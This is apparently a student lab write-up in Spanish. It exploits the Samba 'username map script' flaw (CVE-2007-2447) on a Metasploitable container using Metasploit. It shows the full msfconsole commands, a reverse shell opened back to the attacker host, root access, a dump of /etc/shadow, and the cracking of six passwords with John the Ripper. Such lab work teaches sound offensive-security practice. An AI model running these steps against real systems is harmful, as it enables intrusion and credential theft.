# Atacando CVE-2007-2447 (Samba "username map script") con Metasploit

https://nvd.nist.gov/vuln/detail/cve-2007-2447
https://cwe.mitre.org/data/definitions/78.html

## Preparacion
Este ataque usa Metasploit, que no venia en la imagen (los otros los hicimos a mano).
Lo activamos con INSTALL_METASPLOIT=true en .env y reconstruimos el atacante.

## Reconocimiento
En el scan inicial (evidence/01_nmap_discovery.txt) ya salia Samba:

    139/tcp open netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
    445/tcp open netbios-ssn Samba smbd 3.0.20-Debian (workgroup: WORKGROUP)

## Explotacion con Metasploit
Entramos al atacante y comprobamos que msfconsole esta:

    docker exec -it ssii-pai5-attacker-1 bash
    which msfconsole        # /usr/bin/msfconsole

Lanzamos el modulo:

    msfconsole -q
    spool /evidence/06_samba_usermap.log
    use exploit/multi/samba/usermap_script
    set RHOSTS 172.28.5.20
    set LHOST 172.28.5.10
    run

Salida (captura 02_samba_session.png):

    [*] Started reverse TCP handler on 172.28.5.10:4444
    [*] Command shell session 1 opened (172.28.5.10:4444 -> 172.28.5.20:43408)

Como smbd corre como root, la shell es root directa (captura 03_samba_root_id.png):

    id
    uid=0(root) gid=0(root)
    hostname
    metasploitable

## Post-explotacion: volcado y crackeo de credenciales
Con root volcamos /etc/shadow (captura 04_shadow_dump.png) y lo pasamos a John en el atacante:

    john shadow.txt
    john --show shadow.txt

Resultado: 6 credenciales rotas (captura 05_john_show.png):

    sys:batman
    klog:123456789
    msfadmin:msfadmin
    postgres:postgres
    user:user
    service:service
